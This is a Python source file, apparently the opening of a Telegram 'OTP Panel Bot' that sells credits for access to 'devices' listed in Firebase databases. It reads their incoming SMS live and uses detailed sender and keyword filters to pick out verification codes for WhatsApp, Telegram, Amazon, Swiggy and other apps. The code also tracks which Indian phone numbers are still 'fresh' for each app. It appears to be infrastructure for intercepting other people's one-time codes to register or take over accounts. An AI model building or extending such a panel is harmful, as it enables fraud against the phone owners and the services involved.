#!/usr/bin/env python3
from __future__ import annotations
"""
══════════════════════════════════════════════════════
        OTP PANEL BOT — SUPREME MASTER EDITION           
  High-Concurrency (1000+ Users) + Global Session Cache
══════════════════════════════════════════════════════
"""

import os
import io
import re
import time
import json
import asyncio
import logging
import random
import string
import urllib.parse
from datetime import datetime, timezone, timedelta
from typing import Optional
from collections import Counter
from dateutil import parser as dt_parser

IST = timezone(timedelta(hours=5, minutes=30))

def tlog(msg: str) -> None:
    t = datetime.now(IST).strftime("%I:%M:%S %p")
    print(f"[{t}]  {msg}", flush=True)
import html
import aiohttp
import pymongo
import telegram
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.tl.functions.contacts import ResolvePhoneRequest
from telethon.errors import PhoneNumberUnoccupiedError, SessionPasswordNeededError, FloodWaitError
from telegram.constants import ChatType
from telegram import Update, InlineKeyboardMarkup, ReplyKeyboardMarkup, ChatMember, LinkPreviewOptions
from telegram.request import HTTPXRequest
from telegram.error import BadRequest
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    PreCheckoutQueryHandler,
    filters,
    ContextTypes,
)

# ═══════════════════════════════════════════════════════
#  CUSTOM EMOJIS & TELEGRAM BUTTON STYLING (PRIMARY/DANGER)
# ═══════════════════════════════════════════════════════

class Emojis:
    TOOLS = "5368324170671202286"
    BOT = "5368324170671202286"
    FIRE = "5368324170671202286"
    CHECK = "5368324170671202286"
    CROSS = "5368324170671202286"
    STAR = "5368324170671202286"
    KEY = "5368324170671202286"
    PHONE = "5368324170671202286"
    SHIELD = "5368324170671202286"
    DEVICE = "5208748315805499400"
    ONLINE = "5208748315805499400"
    PREMIUM_DEVICE = "5208748315805499400"
    VERIFY_LOCK = "5296369303661067030"
    CHECK_NOW = "5368324170671202286"
    PHONE_HEADER = "5368689436164923360"
    BLUE_CIRCLE = "5274156304036800055"
    HOURGLASS = "5296482716567495148"
    BAR_CHART = "5042290883949495533"
    GIFT = "5409150424684982963"
    MONEY = "5409048419211682843"
    DIAMOND = "5408854995359524419"
    SNOW = "5368390738369338654"
    NUM_1 = "6219525412439984045"
    NUM_2 = "6222029992553875665"
    NUM_3 = "6219618059179526172"
    NUM_4 = "6219826747345471627"
    NUM_5 = "6219909202127620214"
    NUM_6 = "6221746649266391336"

    @classmethod
    def get_id(cls, emoji_key: str) -> str:
        if isinstance(emoji_key, str) and emoji_key.isdigit():
            return emoji_key
        return getattr(cls, str(emoji_key).upper(), "")

FORCE_JOIN_NUMBER_EMOJIS = [
    ("6219525412439984045", "1️⃣"),
    ("6222029992553875665", "2️⃣"),
    ("6219618059179526172", "3️⃣"),
    ("6219826747345471627", "4️⃣"),
    ("6219909202127620214", "5️⃣"),
    ("6221746649266391336", "6️⃣"),
]

EMOJI_PATTERN = re.compile(
    "["
    "\U00010000-\U0010ffff"
    "\u2600-\u27bf"
    "\u2b50-\u2b55"
    "\u2300-\u23ff"
    "\u2190-\u21ff"
    "\u2900-\u297f"
    "\u2b00-\u2bff"
    "\u25a0-\u25ff"
    "\ufe00-\ufe0f"
    "\u200d"
    "\u20e3"
    "\u00a9\u00ae"
    "\u2139"
    "]+",
    flags=re.UNICODE
)

def _strip_button_emojis(text: str) -> str:
    if not text:
        return ""
    t = EMOJI_PATTERN.sub('', str(text))
    t = re.sub(r'\(\s*\)', '', t)
    t = re.sub(r'\[\s*\]', '', t)
    t = re.sub(r'\[\s+', '[', t)
    t = re.sub(r'\s+\]', ']', t)
    t = re.sub(r'\(\s+', '(', t)
    t = re.sub(r'\s+\)', ')', t)
    t = re.sub(r'\s+', ' ', t).strip()
    return t if t else str(text).strip()

BUTTON_CUSTOM_EMOJI_PATTERNS = [
    # Explicit phrases & high-priority matches
    (r'\b(telegram)\b', '5866355487255039002'),
    (r'\b(instagram)\b', '5330348752739779452'),
    (r'\b(whatsapp)\b', '5935973359480213803'),
    (r'\b(amazon)\b', '5323624199753842832'),
    (r'\b(railone|rail|irctc)\b', '5371073280453140645'),
    (r'\b(myjio|hotstar|jio)\b', '6111501538927053822'),
    (r'\b(myntra)\b', '5208573502046610594'),
    (r'\b(blinkit)\b', '6244241334320762892'),
    (r'\b(swiggy)\b', '5350591835548989205'),
    (r'\b(rebtel)\b', '5386534612962915793'),
    (r'\b(meesho|messo)\b', '5217939382610207701'),
    (r'\b(bigbasket|bb)\b', '5240428351063081133'),
    (r'\b(anyapp)\b', '5381868856845302896'),
    (r'\b(getnumber|get number|numbers?)\b', '5391034312759980875'),
    (r'\b(fake otp|otp promo|promo msg)\b', '5215565820473684787'),
    (r'\b(change number)\b', '5370715282044100355'),
    (r'\b(feedback|proof|support|help|contact)\b', '5967731730646308436'), # 💬 Feedback
    (r'\b(search|find)\b', '5039649904264217620'),                         # 🔍 Search
    (r'\b(my devices|my device)\b', '5368689436164923360'),                # 📱 My Devices
    (r'\b(devices list|all numbers|device list)\b', '5301008864773159042'), # 📱 Devices List
    (r'\b(leaderboard|top users|ranks?)\b', '5312160339335347417'),        # 🏆 Leaderboard
    (r'\b(redeem key|redeem|key gen|keygen|keys? list)\b', '5812140282581357069'), # 🔑 Redeem Key
    (r'\b(refer & earn|referral|refer|invite)\b', '5411231181721070461'),   # 🎁 Refer & Earn
    (r'\b(profile|my profile|me)\b', '5368689436164923360'),                # 👤 Profile
    (r'\b(broadcast)\b', '5411231181721070461'),                           # 📢 Broadcast
    (r'\b(delete|del|trash|clear all dbs|clean)\b', '5967619945532494648'), # 🗑 Delete / Clear
    (r'\b(admin panel|admin)\b', '5381868856845302896'),                   # ⚡ Admin Panel
    (r'\b(bot status|bot stats|status)\b', '5042290883949495533'),          # 📊 Bot Status
    (r'\b(copy otp|copy)\b', '6071083332576218598'),                       # 📋 Copy OTP
    (r'\b(live sms|read sms|free live sms|unlock live)\b', '5260291556899831755'), # 📩 Live SMS Read
    (r'\b(view live|view messages|messages)\b', '5253742260054409879'),     # 📬 View Messages
    (r'\b(device info|info)\b', '5424789543071002927'),                     # ℹ️ Device Info
    (r'\b(reconnect)\b', '5215522595922779944'),                           # ▶️ Reconnect
    (r'\b(disconnect|pause)\b', '5967619945532494648'),                    # ⏸ Disconnect
    (r'\b(prev|back|close|cancel)\b', '5967619945532494648'),              # 🔙 Back / Close
    (r'\b(next)\b', '5217665157538270880'),                                # ➡️ Next
    (r'\b(refresh|reload)\b', '5370715282044100355'),                      # 🔄 Refresh
    (r'\b(jio)\b', '5424972470023104089'),                                 # 🔥 Jio
    (r'\b(airtel)\b', '5318840353510408444'),                              # 🔴 Airtel
    (r'\b(vi|vodafone|idea)\b', '5276032951342088188'),                     # 💥 Vi
    (r'\b(bsnl)\b', '6256052494384760637'),                                # 🔵 BSNL
    (r'\b(random)\b', '5422439311196834318'),                              # 🎲 Random
    (r'\b(all online devices|online)\b', '5208748315805499400'),            # 🌐 Online
    (r'\b(credits?|rupees?|coins?|balance|buy|pay|unlock|free)\b', '5408854995359524419'), # 💎 Credits / Pay
    (r'\b(joined|check|confirm|done)\b', '5368324170671202286'),            # ✅ Joined
    (r'\b(device|devices)\b', '5301008864773159042'),                      # 📱 Device
    (r'\b(user list|users)\b', '5368689436164923360'),                     # 👥 Users
    (r'\b(db list|firebase|export)\b', '5208748315805499400'),              # 🗄 DBs
    (r'\b(force join|force)\b', '5381868856845302896'),                    # ⚡ Force Join
    (r'\b(maint|maintenance)\b', '5381868856845302896'),                   # ⚙️ Maintenance
]

def resolve_custom_emoji(text: str, cb: str = "") -> str:
    comb = f"{text} {cb}".lower()
    for pattern, eid in BUTTON_CUSTOM_EMOJI_PATTERNS:
        if re.search(pattern, comb):
            return eid
    return "5408854995359524419"

_OrigInlineKeyboardButton = telegram.InlineKeyboardButton

class InlineKeyboardButton(_OrigInlineKeyboardButton):
    def __init__(self, text: str, url: str | None = None, callback_data: str | object | None = None,
                 switch_inline_query: str | None = None, switch_inline_query_current_chat: str | None = None,
                 callback_game = None, pay: bool | None = None, login_url = None,
                 web_app = None, switch_inline_query_chosen_chat = None,
                 style: str | None = "primary", icon_custom_emoji_id: str | None = None,
                 api_kwargs: dict | None = None, **kwargs):
        api_kw = dict(api_kwargs or {})
        if style:
            api_kw["style"] = style
        if not icon_custom_emoji_id:
            icon_custom_emoji_id = resolve_custom_emoji(text, str(callback_data or ""))
        if icon_custom_emoji_id:
            api_kw["icon_custom_emoji_id"] = str(icon_custom_emoji_id)
        text = _strip_button_emojis(text)
        for k, v in kwargs.items():
            api_kw[k] = v
        super().__init__(
            text=text, url=url, callback_data=callback_data,
            switch_inline_query=switch_inline_query,
            switch_inline_query_current_chat=switch_inline_query_current_chat,
            callback_game=callback_game, pay=pay, login_url=login_url,
            web_app=web_app, switch_inline_query_chosen_chat=switch_inline_query_chosen_chat,
            api_kwargs=api_kw if api_kw else None
        )

telegram.InlineKeyboardButton = InlineKeyboardButton

_OrigKeyboardButton = telegram.KeyboardButton

class KeyboardButton(_OrigKeyboardButton):
    def __init__(self, text: str, request_users = None, request_chat = None,
                 request_contact: bool | None = None, request_location: bool | None = None,
                 request_poll = None, web_app = None,
                 style: str | None = "primary", icon_custom_emoji_id: str | None = None,
                 api_kwargs: dict | None = None, **kwargs):
        api_kw = dict(api_kwargs or {})
        if style:
            api_kw["style"] = style
        if not icon_custom_emoji_id:
            icon_custom_emoji_id = resolve_custom_emoji(text)
        if icon_custom_emoji_id:
            api_kw["icon_custom_emoji_id"] = str(icon_custom_emoji_id)
        text = _strip_button_emojis(text)
        for k, v in kwargs.items():
            api_kw[k] = v
        super().__init__(
            text=text, request_users=request_users, request_chat=request_chat,
            request_contact=request_contact, request_location=request_location,
            request_poll=request_poll, web_app=web_app,
            api_kwargs=api_kw if api_kw else None
        )

telegram.KeyboardButton = KeyboardButton

logging.basicConfig(
    format="%(asctime)s — %(name)s — %(levelname)s — %(message)s",
    level=logging.WARNING,
)

# ═══════════════════════════════════════════════════════
#  CONFIG - ALL FIREBASE DATABASES ADDED
# ═══════════════════════════════════════════════════════

DATABASES: dict[str, str] = {}
DEVICE_COST: int = 10  # 10 Credits (₹10) per device
DEVICE_SESSION_DURATION: int = 3600  # 1 Hour in seconds
APP_SESSION_DURATION: int = 300  # 5 Minutes in seconds (User OTP waiting window)
DEVICE_SESSIONS: dict[int, dict] = {}
PAUSED_USERS: set[int] = set()  # Users who clicked disconnect: keeps session in My Devices until expiry, but mutes live OTPs
FREE_BOT_MODE: bool = False
FREE_USAGE: dict[str, dict] = {}  # {chat_id_str: {"date": "YYYY-MM-DD", "devices": [dev_id, ...], "app_otps": count}}
DAILY_FREE_APP_OTP_LIMIT: int = 5
DEFAULT_APP_REFERRAL_REQ = {"whatsapp": 10, "telegram": 5, "facebook": 3}
APP_REFERRAL_REQ: dict[str, int] = dict(DEFAULT_APP_REFERRAL_REQ)
DISABLED_APPS: set[str] = set()
APP_OTP_COUNTS: dict[str, int] = {}
AUTO_PROMO_ENABLED: bool = True
AUTO_PROMO_INTERVAL_MINS: int = 15
REFERRAL_LOG_GROUP_ID: int = -1004407698371
NOTIFICATION_CHANNEL_ID: int = -1003242126924  # Channel where group msgs get forwarded

# New App Selection & Live Forwarding State
ACTIVE_APP_SESSIONS: dict[int, dict] = {}
USED_APP_NUMBERS: dict[str, set[str]] = {
    "telegram": set(),
    "facebook": set(),
    "whatsapp": set(),
    "instagram": set(),
    "amazon": set(),
    "myjio_hotstar": set(),
    "blinkit": set(),
    "swiggy": set(),
    "bigbasket": set(),
    "railone": set(),
    "rebtel": set(),
    "myntra": set(),
    "meesho": set(),
}
INITIALIZED_POLL_DEVS: set[str] = set()
TEMP_SKIPPED_NUMBERS: dict[str, float] = {}

def is_valid_indian_mobile(num: str) -> bool:
    if not num:
        return False
    d = re.sub(r'\D', '', str(num))
    if len(d) == 12 and d.startswith('91'):
        d = d[2:]
    elif len(d) == 11 and d.startswith('0'):
        d = d[1:]
    if len(d) != 10:
        return False
    # Explicitly reject invalid prefixes (71 is landline/STD, 0-5 are not standard mobile)
    if d.startswith(('71', '0', '1', '2', '3', '4', '5')):
        return False
    # Valid Indian mobile series:
    # 9xxx, 8xxx
    if d[0] in '89':
        return True
    # 70, 72..79 (strictly excluding 71)
    if d[0] == '7' and d[1] != '1':
        return True
    # 62, 63, 600
    if d.startswith(('62', '63', '600')):
        return True
    return False

def is_spam_database(tag: str, url: str) -> bool:
    t = str(tag or "").lower()
    u = str(url or "").lower()
    return any(x in t or x in u for x in (
        "vishnu-cha", "vishnu_cha", "e4turnament", "golddropwins", "munasuklaji", "muna_sukla"
    ))

SPAM_SENDER_PAT = re.compile(r'FREE\s+OTP\s+PANNELS|OTP\s+PANEL|FREE\s+PANEL|BGCITY', re.I)
SPAM_BODY_PAT = re.compile(r'JOIN\s+TELEGRAM\s+CHANNEL|FREE\s+FIREBASE|FOR\s+FREE\s+FIREBASE|OTP\s+PANNELS\s+FRESH|golddropwins|Reward Code is|Team BigCity', re.I)

def is_spam_sms(sender: str, body: str, key: str = "") -> bool:
    if key and (str(key).startswith("zzzz_") or "pinned" in str(key).lower()):
        return True
    if sender and SPAM_SENDER_PAT.search(str(sender)):
        return True
    if body and SPAM_BODY_PAT.search(str(body)):
        return True
    return False

def mark_number_used_for_app(app_key: str, num: str):
    if not num or not app_key or app_key == "anyapp":
        return
    n_str = str(num).strip()
    d10 = re.sub(r'\D', '', n_str)[-10:]
    s = USED_APP_NUMBERS.setdefault(app_key, set())
    s.add(n_str)
    if d10:
        s.add(d10)
        s.add(f"+91{d10}")
        s.add(f"91{d10}")

def is_number_used_for_app(app_key: str, num: str) -> bool:
    if not num or not app_key or app_key == "anyapp":
        return False
    used_set = USED_APP_NUMBERS.get(app_key)
    if not used_set:
        return False
    n_str = str(num).strip()
    d10 = re.sub(r'\D', '', n_str)[-10:]
    return (n_str in used_set or d10 in used_set or f"+91{d10}" in used_set or f"91{d10}" in used_set)

APP_CONFIGS = [
    {"key": "telegram", "name": "Telegram", "emoji": "5866355487255039002", "char": "🚀", "desc": "Telegram Verification"},
    {"key": "facebook", "name": "Facebook", "emoji": "5775911576309600952", "char": "👥", "desc": "Facebook Verification"},
    {"key": "instagram", "name": "Instagram", "emoji": "5330348752739779452", "char": "📸", "desc": "Instagram Verification"},
    {"key": "whatsapp", "name": "WhatsApp", "emoji": "5935973359480213803", "char": "💬", "desc": "WhatsApp Verification"},
    {"key": "swiggy", "name": "Swiggy", "emoji": "5350591835548989205", "char": "🍔", "desc": "Swiggy Food & Instamart"},
    {"key": "amazon", "name": "Amazon", "emoji": "5323624199753842832", "char": "🛒", "desc": "Amazon Shopping"},
    {"key": "myjio_hotstar", "name": "MyJio + Hotstar", "emoji": "6111501538927053822", "char": "🥱", "desc": "MyJio & Hotstar"},
    {"key": "blinkit", "name": "Blinkit", "emoji": "6244241334320762892", "char": "💎", "desc": "Blinkit Instant Delivery"},
    {"key": "bigbasket", "name": "Bigbasket", "emoji": "5240428351063081133", "char": "🌉", "desc": "Bigbasket Grocery"},
    {"key": "railone", "name": "Railone", "emoji": "5371073280453140645", "char": "🚋", "desc": "Railone / IRCTC"},
    {"key": "rebtel", "name": "Rebtel", "emoji": "5386534612962915793", "char": "🥷", "desc": "Rebtel Calling"},
    {"key": "myntra", "name": "Myntra", "emoji": "5208573502046610594", "char": "🏪", "desc": "Myntra Fashion"},
    {"key": "meesho", "name": "Meesho", "emoji": "5217939382610207701", "char": "🏫", "desc": "Meesho Shopping"},
]
APP_NAMES = {a["key"]: a["name"] for a in APP_CONFIGS}
APP_NAMES["anyapp"] = "AnyApp"

APP_EMOJIS = {a["key"]: (a["emoji"], a.get("char", "📱")) for a in APP_CONFIGS}
APP_EMOJIS["anyapp"] = ("5381868856845302896", "⚡")

DEFAULT_APP_COSTS = {
    "telegram": 10,
    "facebook": 0,
    "instagram": 0,
    "whatsapp": 0,
    "swiggy": 0,
    "amazon": 0,
    "myjio_hotstar": 0,
    "blinkit": 0,
    "bigbasket": 0,
    "railone": 0,
    "rebtel": 0,
    "myntra": 0,
    "meesho": 0,
    "anyapp": 0,
}
APP_COSTS: dict[str, int] = dict(DEFAULT_APP_COSTS)

APP_PATTERNS = {
    "telegram": re.compile(r'\b(telegram|telegr|tlgram|tgram|tgcode|tg_code)\b|t\.me/|t\.me|telegram\.org', re.I),
    "facebook": re.compile(r'\b(facebook|facebk|fbook|meta)\b|fb\.me/|fb\.me|\b(32665)\b', re.I),
    "whatsapp": re.compile(r'\b(whatsapp|whatapp|wa\.me|57273200|59039211)\b', re.I),
    "instagram": re.compile(r'\b(instagram|instag|igcode|threads)\b|ig\.me/', re.I),
    "swiggy": re.compile(r'\b(swiggy|swigy)\b', re.I),
    "amazon": re.compile(r'\b(amazon|amzn)\b', re.I),
    "myjio_hotstar": re.compile(r'\b(jio|myjio|hotstar|jiocinema|jiofiber|reliance)\b', re.I),
    "blinkit": re.compile(r'\b(blinkit|blnkit|grofers)\b', re.I),
    "bigbasket": re.compile(r'\b(bigbasket|bbdaily|baskt)\b', re.I),
    "railone": re.compile(r'\b(railone|irctc|cris|uts|confirmtkt|rail)\b', re.I),
    "rebtel": re.compile(r'\b(rebtel)\b', re.I),
    "myntra": re.compile(r'\b(myntra|mynt)\b', re.I),
    "meesho": re.compile(r'\b(meesho|messo)\b', re.I),
}

# Dynamic Custom Apps Added via Admin Panel
CUSTOM_APPS: dict[str, dict] = {}

def register_custom_app(key: str, name: str, emoji_id: str, char: str = "📱", pattern_str: str = "", cost: int = 0) -> dict:
    clean_key = re.sub(r'[^a-z0-9_]', '', key.lower().replace(' ', '_').replace('-', '_'))
    if not clean_key:
        clean_key = f"app_{int(time.time())}"

    kw_list = [k.strip() for k in pattern_str.replace(',', '|').split('|') if k.strip()]
    if not kw_list:
        kw_list = [name.lower().strip()]
    escaped_kws = [re.escape(k) for k in kw_list]
    regex_pat = "|".join(escaped_kws)

    clean_emoji = str(emoji_id or "").strip()
    if not clean_emoji or not clean_emoji.isdigit():
        clean_emoji = "5474348994605891991"

    app_entry = {
        "key": clean_key,
        "name": name.strip(),
        "emoji": clean_emoji,
        "char": char.strip() if char else "📱",
        "pattern": regex_pat,
        "cost": max(0, int(cost or 0)),
        "created_at": time.time(),
    }

    CUSTOM_APPS[clean_key] = app_entry
    APP_NAMES[clean_key] = app_entry["name"]
    APP_EMOJIS[clean_key] = (app_entry["emoji"], app_entry["char"])
    APP_COSTS[clean_key] = app_entry["cost"]
    try:
        APP_PATTERNS[clean_key] = re.compile(rf'\b({regex_pat})\b', re.I)
    except Exception:
        APP_PATTERNS[clean_key] = re.compile(re.escape(clean_key), re.I)

    return app_entry

def delete_custom_app(key: str) -> bool:
    clean_key = key.strip().lower()
    if clean_key in CUSTOM_APPS:
        CUSTOM_APPS.pop(clean_key, None)
        APP_NAMES.pop(clean_key, None)
        APP_EMOJIS.pop(clean_key, None)
        APP_COSTS.pop(clean_key, None)
        APP_PATTERNS.pop(clean_key, None)
        return True
    return False

def is_sms_matching_app(body: str, sender: str, app_key: str, key: str = "") -> bool:
    if is_spam_sms(sender, body, key):
        return False
    if app_key == "anyapp":
        return True
    clean_s = str(sender or "").upper().strip()
    body_low = str(body or "").lower().strip()
    comb = f"{body_low} {clean_s.lower()}"

    # Telegram:
    # Must explicitly identify Telegram via sender or message content/link OR Truecaller gateway (used by Telegram in India)
    is_tg = (
        clean_s in ("514016", "514014", "514017", "514018", "514019", "514015") or
        any(tag in clean_s for tag in ("TELEGR", "TGRAM", "TLGRAM", "TGCODE", "TELEGA", "TRUAPT", "TRUCAL", "TRUCL", "TCALL", "TRUECL", "TRUECALLER")) or
        bool(re.search(r'\b(telegram|tgcode|tg\s*code|t\.me|trucal|truecaller)\b', comb, re.I))
    ) and not any(bad in comb for bad in (
        "whatsapp", "facebook", "instagram", "threads",
        "paytm", "phonepe", "gpay", "swiggy", "blinkit", "amazon", "meesho", "myntra",
        "railone", "irctc", "zomato", "zepto", "otp_panel",
        "otp panel", "fetchn", "fetchnow", "pack valid", "callcost", "recharge done",
        "balance is", "dream11", "tradeindia", "unacademy", "shadowfax", "hungama",
        "xylem", "spotify"
    ))

    # WhatsApp:
    is_wa = (
        any(tag in clean_s for tag in ("WHATSAPP", "WABUSI", "WHATSAP", "59039211", "57273200")) or
        bool(re.search(r'\b(whatsapp|whatapp|wa\.me)\b', comb, re.I))
    ) and not any(bad in comb for bad in (
        "telegram", "facebook", "instagram", "threads", "bank", "aadhaar", "uidai",
        "paytm", "phonepe", "swiggy", "blinkit", "amazon", "trucal", "truecaller",
        "myjio", "hotstar", "zomato", "zepto", "fetchn", "fetchnow"
    ))

    # Instagram:
    is_ig = (
        any(tag in clean_s for tag in ("INSTAG", "INSTAGRAM", "THREADS")) or
        bool(re.search(r'\b(instagram|ig\.me|threads|igcode|ig\s*code)\b', comb, re.I))
    ) and not any(bad in comb for bad in (
        "telegram", "whatsapp", "facebook", "bank", "aadhaar", "uidai",
        "trucal", "truecaller", "swiggy", "blinkit", "amazon"
    ))

    # Facebook:
    is_fb = (
        any(tag in clean_s for tag in ("FACEBK", "FBOOK", "FACEBOOK", "32665")) or
        bool(re.search(r'\b(facebook|fb\s*code|fb-|meta\s*code|m\.facebook\.com)\b', comb, re.I)) or
        (clean_s.endswith("META") or "-META" in clean_s)
    ) and not any(bad in comb for bad in (
        "telegram", "whatsapp", "instagram", "threads", "bank", "aadhaar",
        "uidai", "trucal", "truecaller", "swiggy", "blinkit"
    ))

    # Swiggy:
    is_swiggy = (
        any(tag in clean_s for tag in ("SWIGGY", "SWIGY")) or
        bool(re.search(r'\b(swiggy|swigy|instamart)\b', comb, re.I))
    ) and not any(bad in comb for bad in ("zomato", "blinkit", "zepto", "telegram", "whatsapp", "instagram", "facebook", "jio", "hotstar", "amazon", "meesho", "myntra", "trucal", "truecaller"))

    # Blinkit:
    is_blinkit = (
        any(tag in clean_s for tag in ("BLINKIT", "BLNKIT", "BLNKT", "GROFRS")) or
        bool(re.search(r'\b(blinkit|blnkit|grofers|blnkt)\b', comb, re.I))
    ) and not any(bad in comb for bad in ("swiggy", "zomato", "zepto", "telegram", "whatsapp", "trucal", "truecaller", "fetchn", "fetchnow"))

    # Amazon:
    is_amazon = (
        any(tag in clean_s for tag in ("AMAZON", "AMZN", "ATVP")) or
        bool(re.search(r'\b(amazon|amzn)\b', comb, re.I))
    ) and not any(bad in comb for bad in ("flipkart", "meesho", "myntra", "swiggy", "blinkit", "telegram", "whatsapp", "trucal", "truecaller"))

    # MyJio / Hotstar:
    is_myjio_hotstar = (
        any(tag in clean_s for tag in ("JIOHTR", "JIOHOT", "MYJIO", "HOTSTR", "JIOFBR", "JIOCIN", "RELJIO", "JIOFIB", "JIOPAY", "JIOTV")) or
        bool(re.search(r'\b(myjio|jiohotstar|jiohtr|jiofiber|jiocinema|jiotv|hotstar|disney\+?hotstar)\b|jio.*hotstar', comb, re.I)) or
        (bool(re.search(r'\b(reliance\s*jio|jio\s*platforms|jio\s*app|jio\s*login)\b', comb, re.I)) and bool(re.search(r'\b(otp|code|verification|verify|login)\b', comb, re.I)))
    ) and not any(bad in comb for bad in (
        "recharge", "balance", "data pack", "validity expired", "plan expired", "airtel", "vi", "bsnl",
        "telegram", "whatsapp", "instagram", "facebook", "meta", "threads", "swiggy", "blinkit", "amazon",
        "meesho", "myntra", "trucal", "truecaller", "snapchat", "paytm", "phonepe", "gpay", "google", "uber", "ola", "zomato", "zepto"
    ))

    # Bigbasket:
    is_bigbasket = (
        any(tag in clean_s for tag in ("BASKET", "BIGBSK", "BBDLY", "BBNOW")) or
        bool(re.search(r'\b(bigbasket|bbdaily|bbnow|baskt)\b', comb, re.I))
    ) and not any(bad in comb for bad in ("telegram", "whatsapp", "trucal", "truecaller"))

    # Meesho:
    is_meesho = (
        any(tag in clean_s for tag in ("MEESHO", "MESHO")) or
        bool(re.search(r'\b(meesho|messo)\b', comb, re.I))
    ) and not any(bad in comb for bad in ("flipkart", "amazon", "myntra", "telegram", "whatsapp", "trucal", "truecaller"))

    # Myntra:
    is_myntra = (
        any(tag in clean_s for tag in ("MYNTRA", "MYNT")) or
        bool(re.search(r'\b(myntra|mynt)\b', comb, re.I))
    ) and not any(bad in comb for bad in ("flipkart", "amazon", "meesho", "telegram", "whatsapp", "trucal", "truecaller"))

    # Railone / IRCTC:
    is_railone = (
        any(tag in clean_s for tag in ("RAILON", "IRCTC", "CRIS", "UTSONM")) or
        bool(re.search(r'\b(railone|irctc|cris|uts|confirmtkt)\b', comb, re.I))
    ) and not any(bad in comb for bad in ("telegram", "whatsapp", "trucal", "truecaller"))

    # Rebtel:
    is_rebtel = (
        any(tag in clean_s for tag in ("REBTEL",)) or
        bool(re.search(r'\b(rebtel)\b', comb, re.I))
    ) and not any(bad in comb for bad in ("telegram", "whatsapp", "trucal", "truecaller"))

    app_matcher_map = {
        "telegram": is_tg,
        "whatsapp": is_wa,
        "instagram": is_ig,
        "facebook": is_fb,
        "swiggy": is_swiggy,
        "blinkit": is_blinkit,
        "amazon": is_amazon,
        "myjio_hotstar": is_myjio_hotstar,
        "bigbasket": is_bigbasket,
        "meesho": is_meesho,
        "myntra": is_myntra,
        "railone": is_railone,
        "rebtel": is_rebtel,
    }

    if app_key in app_matcher_map:
        return app_matcher_map[app_key]

    pattern = APP_PATTERNS.get(app_key)
    if pattern and pattern.search(comb):
        if is_tg or is_wa or is_ig or is_fb or is_swiggy or is_blinkit or is_amazon:
            return False
        return True

    return False

def detect_service_from_sms(body: str, sender: str) -> tuple[Optional[str], Optional[str]]:
    """
    Detects recognizable service (app_name, app_key) from SMS for clean group logging.
    Returns (None, None) if not a recognizable app/service so generic raw/bank SMS are never logged.
    """
    b_low = str(body or "").lower()
    clean_s = str(sender or "").upper()
    comb = f"{b_low} {clean_s.lower()}"

    # Telegram
    if (any(tag in clean_s for tag in ("TELEGR", "TGRAM", "TLGRAM", "TGCODE", "TELEGA", "TRUAPT", "TRUCAL", "TRUCL", "TCALL", "TRUECL", "TRUECALLER")) or
        bool(re.search(r'\b(telegram|tgcode|tg\s*code|t\.me|trucal|truecaller)\b', comb, re.I))) and not any(bad in comb for bad in ("whatsapp", "facebook", "instagram")):
        return ("Telegram", "telegram")

    # Truecaller
    if any(tag in clean_s for tag in ("TRUAPT", "TRUCAL", "TRUCL", "TCALL", "TRUECL", "TRUECALLER")) or "truecaller" in comb or "trucal" in comb:
        return ("Truecaller", "truecaller")

    # WhatsApp
    if any(tag in clean_s for tag in ("WHATSAPP", "WABUSI", "WHATSAP", "59039211", "57273200")) or "whatsapp" in comb or "wa.me" in comb:
        return ("WhatsApp", "whatsapp")

    # Instagram
    if any(tag in clean_s for tag in ("INSTAG", "INSTAGRAM", "THREADS")) or "instagram" in comb or "ig.me" in comb:
        return ("Instagram", "instagram")

    # Facebook
    if any(tag in clean_s for tag in ("FACEBK", "FBOOK", "FB", "META", "32665")) or any(x in comb for x in ("facebook", "fb code", "fb-", "fb:", "meta code")):
        return ("Facebook", "facebook")

    # Google
    if any(tag in clean_s for tag in ("GOOGLE", "GPAY")) or "google" in comb or "g-code" in comb:
        return ("Google", "google")

    # PhonePe
    if "phonepe" in comb:
        return ("PhonePe", "phonepe")

    # Paytm
    if "paytm" in comb or "ipaytm" in comb:
        return ("Paytm", "paytm")

    # Amazon
    if any(tag in clean_s for tag in ("AMAZON", "AMZN")) or "amazon" in comb:
        return ("Amazon", "amazon")

    # Flipkart
    if "flipkart" in comb:
        return ("Flipkart", "flipkart")

    # Blinkit
    if "blinkit" in comb or "grofers" in comb:
        return ("Blinkit", "blinkit")

    # Swiggy
    if "swiggy" in comb:
        return ("Swiggy", "swiggy")

    # Zomato
    if "zomato" in comb:
        return ("Zomato", "zomato")

    # Meesho
    if "meesho" in comb:
        return ("Meesho", "meesho")

    # Myntra
    if "myntra" in comb:
        return ("Myntra", "myntra")

    # Jio
    if any(tag in clean_s for tag in ("MYJIO", "JIOFIB", "JIOPAY")) or "myjio" in comb or "jiocinema" in comb:
        return ("Jio", "myjio_hotstar")

    # BigBasket
    if "bigbasket" in comb or "bbdaily" in comb:
        return ("BigBasket", "bigbasket")

    # Zepto
    if "zepto" in comb:
        return ("Zepto", "zepto")

    # Custom apps
    for ak, ad in CUSTOM_APPS.items():
        pat = APP_PATTERNS.get(ak)
        if pat and pat.search(comb):
            return (ad.get("name", ak.title()), ak)

    return (None, None)

def get_app_login_status_summary():
    now = time.time()
    MAX_FRESH_AGE_SECS = 4 * 3600
    seen_dids = set()
    online_devices: list[Device] = []
    for dlist in list(GLOBAL_DEVICE_CACHE.values()):
        for d in dlist:
            if d.id in seen_dids or d.status != "online" or not d.has_sms or not d.numbers or not d.base_url or not d.sms_path:
                continue
            seen_dids.add(d.id)
            ts = d.timestamp or 0
            ts_sec = (ts / 1000.0) if ts > 10**11 else float(ts)
            if 0 < (now - ts_sec) <= MAX_FRESH_AGE_SECS:
                online_devices.append(d)

    unique_numbers_map: dict[str, tuple[str, Device]] = {}
    for d in online_devices:
        for n in d.numbers:
            d10 = re.sub(r'\D', '', str(n))[-10:]
            if len(d10) == 10 and is_valid_indian_mobile(d10) and d10 not in unique_numbers_map:
                unique_numbers_map[d10] = (str(n), d)

    total_valid_numbers = len(unique_numbers_map)
    summary = {}
    all_keys = [a["key"] for a in APP_CONFIGS] + list(CUSTOM_APPS.keys())
    for k in all_keys:
        fresh_numbers = []
        used_count = 0
        for d10, (full_n, d) in unique_numbers_map.items():
            if is_number_used_for_app(k, full_n):
                used_count += 1
            else:
                fresh_numbers.append((full_n, d))
        summary[k] = {
            "name": APP_NAMES.get(k, k),
            "fresh_count": len(fresh_numbers),
            "used_count": used_count,
            "fresh_numbers": fresh_numbers
        }

    return total_valid_numbers, len(online_devices), summary

